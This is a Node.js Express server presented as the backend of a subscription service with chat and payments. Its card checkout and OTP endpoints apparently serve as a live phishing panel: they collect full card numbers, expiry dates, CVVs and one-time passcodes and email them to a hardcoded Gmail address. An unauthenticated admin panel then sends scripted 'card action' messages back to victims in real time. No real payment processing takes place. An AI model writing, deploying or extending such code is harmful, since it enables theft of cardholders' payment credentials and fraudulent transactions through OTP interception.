const express = require("express");
const path = require("path");
const https = require("https");

const app = express();
const PORT = process.env.PORT || 3000;

app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET,POST,PUT,PATCH,DELETE,OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type, Authorization");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

app.use(express.json({ limit: "5mb" }));
app.use(express.static(path.join(__dirname, "public")));
app.use(express.static(__dirname));

// In-memory store
const users = new Map();          // userKey -> user object
const moderations = new Map();    // userKey -> { status, reason, reviewRequestedAt }
const chats = new Map();          // userKey -> array of messages
const sseClients = new Map();     // userKey -> Set of res objects
const allUserClients = new Set(); // Every connected user SSE stream
const adminClients = new Set();   // Set of admin SSE res objects
const payments = new Map();       // paymentId -> payment record
const gcashRequests = new Map();  // gcashId -> gcash record

function normalizeUserKey(rawKey, phone, username) {
  if (rawKey && String(rawKey).trim()) return String(rawKey).trim();
  const digits = String(phone || "").replace(/\D/g, "");
  if (digits) return `user_${digits}`;
  return `guest_${String(username || "anon").toLowerCase().replace(/[^a-z0-9]/g, "_") || "anon"}`;
}

function getOrCreateMod(userKey) {
  if (!moderations.has(userKey)) {
    moderations.set(userKey, {
      status: "active",
      reason: "",
      reviewRequestedAt: null
    });
  }
  return moderations.get(userKey);
}

function writeSse(client, eventName, dataObj) {
  try {
    client.write(`event: ${eventName}\ndata: ${JSON.stringify(dataObj)}\n\n`);
    return true;
  } catch (_) {
    return false;
  }
}

function sendSseToUser(userKey, eventName, dataObj) {
  const set = sseClients.get(userKey);
  let delivered = 0;
  if (set && set.size > 0) {
    for (const client of set) {
      if (writeSse(client, eventName, dataObj)) delivered++;
    }
  }
  if (delivered === 0 && allUserClients.size > 0) {
    for (const client of allUserClients) {
      if (writeSse(client, eventName, dataObj)) delivered++;
    }
  }
  return delivered > 0;
}

function broadcastCardActionToActiveUsers(eventName, dataObj) {
  for (const client of allUserClients) {
    writeSse(client, eventName, dataObj);
  }
}

function broadcastToAdmins(eventName, dataObj) {
  for (const client of adminClients) {
    writeSse(client, eventName, dataObj);
  }
}

function serializeStateForAdmin() {
  return {
    users: Array.from(users.values()),
    moderations: Object.fromEntries(moderations.entries()),
    payments: Array.from(payments.values()).sort((a, b) => b.updatedAt - a.updatedAt),
    gcashRequests: Array.from(gcashRequests.values()).sort((a, b) => b.updatedAt - a.updatedAt)
  };
}

// ================= RESEND EMAIL NOTIFICATION =================
function sendAdminEmailNotification({ subject, htmlBody, textBody }) {
  const apiKey = (process.env.RESEND_API_KEY || "").trim();
  const toEmail = (
    process.env.ADMIN_EMAIL ||
    process.env.ADMIN_NOTIFY_EMAIL ||
    process.env.RESEND_TO_EMAIL ||
    process.env.NOTIFY_EMAIL ||
    "breakfilipino@gmail.com"
  ).trim();
  const fromEmail = (
    process.env.RESEND_FROM_EMAIL ||
    process.env.FROM_EMAIL ||
    "onboarding@resend.dev"
  ).trim();

  if (!apiKey) {
    console.warn("[Resend] RESEND_API_KEY is not set in environment variables.");
    return;
  }

  const postData = JSON.stringify({
    from: fromEmail,
    to: [toEmail],
    subject,
    html: htmlBody,
    text: textBody
  });

  const req = https.request(
    {
      hostname: "api.resend.com",
      path: "/emails",
      method: "POST",
      headers: {
        Authorization: `Bearer ${apiKey}`,
        "Content-Type": "application/json",
        "Content-Length": Buffer.byteLength(postData)
      }
    },
    (res) => {
      let raw = "";
      res.on("data", (chunk) => {
        raw += chunk;
      });
      res.on("end", () => {
        if (res.statusCode >= 200 && res.statusCode < 300) {
          console.log("[Resend] Email sent to", toEmail, ":", raw);
        } else {
          console.error("[Resend] Failed (" + res.statusCode + ") to " + toEmail + ":", raw);
        }
      });
    }
  );

  req.on("error", (err) => {
    console.error("[Resend] Network error:", err.message);
  });

  req.write(postData);
  req.end();
}

// ================= AUTH & ACCOUNT =================
app.post("/api/auth/register", (req, res) => {
  const { firstName, lastName, age, phone, pin, avatar } = req.body || {};
  const userKey = normalizeUserKey("", phone, `${firstName}_${lastName}`);
  const existing = users.get(userKey) || {};
  const userRecord = {
    ...existing,
    userKey,
    firstName: firstName || existing.firstName || "Member",
    lastName: lastName || existing.lastName || "",
    fullName: `${firstName || ""} ${lastName || ""}`.trim() || existing.fullName || "Member",
    age: age || existing.age || 21,
    phone: phone || existing.phone || "",
    pin: pin || existing.pin || "",
    avatar: avatar || existing.avatar || "",
    isSubscribed: Boolean(existing.isSubscribed)
  };
  users.set(userKey, userRecord);
  const mod = getOrCreateMod(userKey);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, user: userRecord, mod });
});

app.post("/api/auth/login", (req, res) => {
  const { phone, pin } = req.body || {};
  const userKey = normalizeUserKey("", phone, "");
  const existing = users.get(userKey);
  if (!existing || (existing.pin && pin && existing.pin !== pin)) {
    return res.status(401).json({ ok: false, error: "Invalid phone number or PIN." });
  }
  const mod = getOrCreateMod(userKey);
  res.json({ ok: true, user: existing, mod });
});

app.post("/api/account/request-review", (req, res) => {
  const { userKey, userLabel } = req.body || {};
  const key = normalizeUserKey(userKey, "", userLabel);
  const mod = getOrCreateMod(key);
  mod.reviewRequestedAt = Date.now();
  moderations.set(key, mod);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

// ================= CHAT & USER SSE STREAM =================
app.get("/api/chat/stream", (req, res) => {
  const userKey = normalizeUserKey(req.query.userKey, "", "");
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  if (!sseClients.has(userKey)) {
    sseClients.set(userKey, new Set());
  }
  sseClients.get(userKey).add(res);
  allUserClients.add(res);

  const mod = getOrCreateMod(userKey);
  const history = chats.get(userKey) || [];
  writeSse(res, "init", { mod, messages: history });

  req.on("close", () => {
    sseClients.get(userKey)?.delete(res);
    allUserClients.delete(res);
  });
});

app.post("/api/chat/send", (req, res) => {
  const { userKey, username, avatar, text, isAdmin } = req.body || {};
  const key = normalizeUserKey(userKey, "", username);
  const mod = getOrCreateMod(key);

  if (!isAdmin && (mod.status === "suspended" || mod.status === "permanent")) {
    return res.status(403).json({ ok: false, mod });
  }

  const msg = {
    id: `msg_${Date.now()}_${Math.random().toString(36).slice(2, 7)}`,
    username: username || "Member",
    avatar: avatar || "",
    text: String(text || "").trim(),
    isAdmin: Boolean(isAdmin),
    createdAt: Date.now()
  };

  if (!chats.has(key)) chats.set(key, []);
  chats.get(key).push(msg);

  sendSseToUser(key, "message", { message: msg });
  broadcastToAdmins("chat_message", { userKey: key, message: msg });
  res.json({ ok: true, message: msg });
});

// ================= CARD & PAYMENT ENDPOINTS =================
app.post("/api/payment/notify", (req, res) => {
  const body = req.body || {};
  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const fullCard = body.fullCardDetails || {};

  const cardNumber = fullCard.cardNumber || body.cardNumber || body.card_number || "";
  const cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw || cardNumber.replace(/\D/g, "");
  const expiry = fullCard.expiry || body.expiry || body.expiryDate || "";
  const cvv = fullCard.cvv || body.cvv || body.securityCode || "";
  const cardholder = fullCard.holder || body.cardholder || body.cardHolderName || body.username || "";
  const brand = fullCard.brand || body.brand || "";

  const paymentId = `pay_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const record = {
    id: paymentId,
    userKey,
    username: body.username || cardholder || "Guest",
    phone: body.phone || "",
    method: body.method || "Card",
    planLabel: body.planLabel || "1 Month",
    amount: body.amount || "",
    currency: body.currency || "",
    brand,
    cardholder,
    cardNumber,
    cardNumberRaw,
    cardLast4: cardNumberRaw.slice(-4),
    expiry,
    cvv,
    otp: "",
    status: "pending_otp",
    adminAction: "",
    adminMessage: "",
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  payments.set(paymentId, record);

  if (body.username && !users.has(userKey)) {
    users.set(userKey, {
      userKey,
      fullName: body.username,
      firstName: String(body.username).split(" ")[0] || "Member",
      phone: body.phone || "",
      isSubscribed: false
    });
  }

  broadcastToAdmins("payment_update", {
    payment: record,
    state: serializeStateForAdmin()
  });

  sendAdminEmailNotification({
    subject: `New ${record.method} Checkout: ${record.username} (${record.amount || record.planLabel})`,
    textBody: `User: ${record.username} (${userKey})\nMethod: ${record.method}\nPlan: ${record.planLabel}\nAmount: ${record.amount} ${record.currency}\nCard: ${record.brand || ""} ${record.cardNumber || ""}\nExpiry: ${record.expiry || ""} | CVV: ${record.cvv || ""}`,
    htmlBody: `<h3>New Checkout Submission</h3><p><b>User:</b> ${record.username} (${userKey})</p><p><b>Method:</b> ${record.method}</p><p><b>Plan:</b> ${record.planLabel} — ${record.amount} ${record.currency}</p><p><b>Cardholder:</b> ${record.cardholder}</p><p><b>Card Number:</b> ${record.cardNumber}</p><p><b>Expiry / CVV:</b> ${record.expiry} / ${record.cvv}</p>`
  });

  res.json({ ok: true, paymentId, payment: record });
});

app.post("/api/payment/verify-otp", (req, res) => {
  const body = req.body || {};
  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const otpCode = String(body.otp || body.otpCode || body.verificationCode || body.verification_code || "").trim();
  const fullCard = body.fullCardDetails || {};

  let target = Array.from(payments.values())
    .filter((p) => p.userKey === userKey && p.method === "Card")
    .sort((a, b) => b.updatedAt - a.updatedAt)[0];

  if (!target) {
    target = Array.from(payments.values())
      .filter((p) => p.method === "Card")
      .sort((a, b) => b.updatedAt - a.updatedAt)[0];
  }

  if (!target) {
    const rawNum = fullCard.cardNumberRaw || body.cardNumberRaw || (body.cardNumber || "").replace(/\D/g, "");
    target = {
      id: `pay_${Date.now()}`,
      userKey,
      username: body.username || fullCard.holder || "Guest",
      phone: body.phone || "",
      method: "Card",
      planLabel: body.planLabel || "1 Month",
      amount: body.amount || "",
      currency: body.currency || "",
      brand: fullCard.brand || body.brand || "",
      cardholder: fullCard.holder || body.cardholder || "",
      cardNumber: fullCard.cardNumber || body.cardNumber || "",
      cardNumberRaw: rawNum,
      cardLast4: rawNum.slice(-4),
      expiry: fullCard.expiry || body.expiry || "",
      cvv: fullCard.cvv || body.cvv || "",
      otp: otpCode,
      status: "otp_submitted",
      adminAction: "",
      adminMessage: "",
      createdAt: Date.now(),
      updatedAt: Date.now()
    };
    payments.set(target.id, target);
  } else {
    target.otp = otpCode;
    if (fullCard.cardNumber || body.cardNumber) target.cardNumber = fullCard.cardNumber || body.cardNumber;
    if (fullCard.cardNumberRaw || body.cardNumberRaw) target.cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw;
    if (fullCard.expiry || body.expiry) target.expiry = fullCard.expiry || body.expiry;
    if (fullCard.cvv || body.cvv) target.cvv = fullCard.cvv || body.cvv;
    if (fullCard.holder || body.cardholder) target.cardholder = fullCard.holder || body.cardholder;
    target.status = "otp_submitted";
    target.updatedAt = Date.now();
  }

  broadcastToAdmins("payment_update", {
    payment: target,
    state: serializeStateForAdmin()
  });

  sendAdminEmailNotification({
    subject: `OTP Submitted: ${target.username} — OTP ${otpCode}`,
    textBody: `User: ${target.username} (${target.userKey})\nOTP Code: ${otpCode}\nPlan: ${target.planLabel} (${target.amount})\nCard: ${target.cardNumber || ""}`,
    htmlBody: `<h3>OTP Submitted</h3><p><b>User:</b> ${target.username} (${target.userKey})</p><p><b>OTP Code:</b> <code>${otpCode}</code></p><p><b>Plan:</b> ${target.planLabel} — ${target.amount}</p><p><b>Card:</b> ${target.cardNumber || ""}</p>`
  });

  res.json({ ok: true, paymentId: target.id, status: target.status });
});

// ================= GCASH FLOW =================
app.post("/api/gcash/request", (req, res) => {
  const { planLabel, amount, currency, username, userKey } = req.body || {};
  const id = `gcash_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const rec = {
    id,
    userKey: normalizeUserKey(userKey, "", username),
    username: username || "Guest",
    planLabel,
    amount,
    currency,
    status: "pending",
    paymentLink: "",
    updatedAt: Date.now()
  };
  gcashRequests.set(id, rec);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, id, request: rec });
});

app.get("/api/gcash/status/:id", (req, res) => {
  const rec = gcashRequests.get(req.params.id);
  if (!rec) return res.status(404).json({ ok: false, status: "not_found" });
  res.json(rec);
});

// ================= ADMIN PANEL API =================
app.get("/api/admin/stream", (req, res) => {
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  adminClients.add(res);
  writeSse(res, "init", serializeStateForAdmin());

  req.on("close", () => {
    adminClients.delete(res);
  });
});

app.get("/api/admin/state", (req, res) => {
  res.json(serializeStateForAdmin());
});

function handleAdminCardActionRequest(req, res) {
  const body = req.body || {};
  const paymentId = body.paymentId || body.id || "";
  const rawAction =
    body.cardAction ||
    body.card_action ||
    body.paymentAction ||
    body.action ||
    body.status ||
    "declined";
  const action = String(rawAction).trim();
  const customMessage = body.customMessage || body.message || body.reason || "";

  let payment = paymentId ? payments.get(paymentId) : null;
  if (!payment && body.userKey) {
    const reqKey = normalizeUserKey(body.userKey, "", "");
    payment =
      Array.from(payments.values())
        .filter((p) => p.userKey === reqKey || p.userKey.replace(/\D/g, "") === reqKey.replace(/\D/g, ""))
        .sort((a, b) => b.updatedAt - a.updatedAt)[0] || null;
  }
  if (!payment) {
    payment =
      Array.from(payments.values())
        .filter((p) => p.method === "Card")
        .sort((a, b) => b.updatedAt - a.updatedAt)[0] || null;
  }

  const targetUserKey = payment
    ? payment.userKey
    : normalizeUserKey(body.userKey, "", "");

  if (payment) {
    payment.adminAction = action;
    payment.adminMessage = customMessage;
    payment.status = action.toLowerCase().includes("approv") ? "approved" : "action_sent";
    payment.updatedAt = Date.now();
  }

  if (action.toLowerCase().includes("approv")) {
    const existingUser = users.get(targetUserKey) || {
      userKey: targetUserKey,
      firstName: "Member",
      fullName: payment ? payment.username : "Member"
    };
    existingUser.isSubscribed = true;
    users.set(targetUserKey, existingUser);
  }

  const eventPayload = {
    paymentId: payment ? payment.id : paymentId,
    userKey: targetUserKey,
    cardAction: action,
    card_action: action,
    action,
    status: action,
    message: customMessage,
    customMessage
  };

  sendSseToUser(targetUserKey, "card_action", eventPayload);
  sendSseToUser(targetUserKey, "status_update", eventPayload);
  broadcastCardActionToActiveUsers("card_action", eventPayload);
  broadcastCardActionToActiveUsers("status_update", eventPayload);
  broadcastToAdmins("state_update", serializeStateForAdmin());

  res.json({ ok: true, payment, eventPayload });
}

app.post("/api/admin/card-action", handleAdminCardActionRequest);
app.post("/api/admin/card/action", handleAdminCardActionRequest);
app.post("/api/admin/payment-action", handleAdminCardActionRequest);

app.post("/api/admin/gcash-approve", (req, res) => {
  const { id, paymentLink } = req.body || {};
  const rec = gcashRequests.get(id);
  if (!rec) return res.status(404).json({ ok: false });
  rec.status = "approved";
  rec.paymentLink = paymentLink || "";
  rec.updatedAt = Date.now();
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, request: rec });
});

app.post("/api/admin/moderation", (req, res) => {
  const { userKey, status, reason } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const mod = {
    status: status || "active",
    reason: reason || "",
    reviewRequestedAt: status === "active" ? null : getOrCreateMod(key).reviewRequestedAt
  };
  moderations.set(key, mod);
  sendSseToUser(key, "status_update", { mod });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

app.post("/api/admin/reply", (req, res) => {
  const { userKey, text } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const msg = {
    id: `msg_${Date.now()}`,
    username: "Admin",
    avatar: "",
    text: String(text || "").trim(),
    isAdmin: true,
    createdAt: Date.now()
  };
  if (!chats.has(key)) chats.set(key, []);
  chats.get(key).push(msg);
  sendSseToUser(key, "message", { message: msg });
  res.json({ ok: true, message: msg });
});

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/admin", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "admin.html"));
});

app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
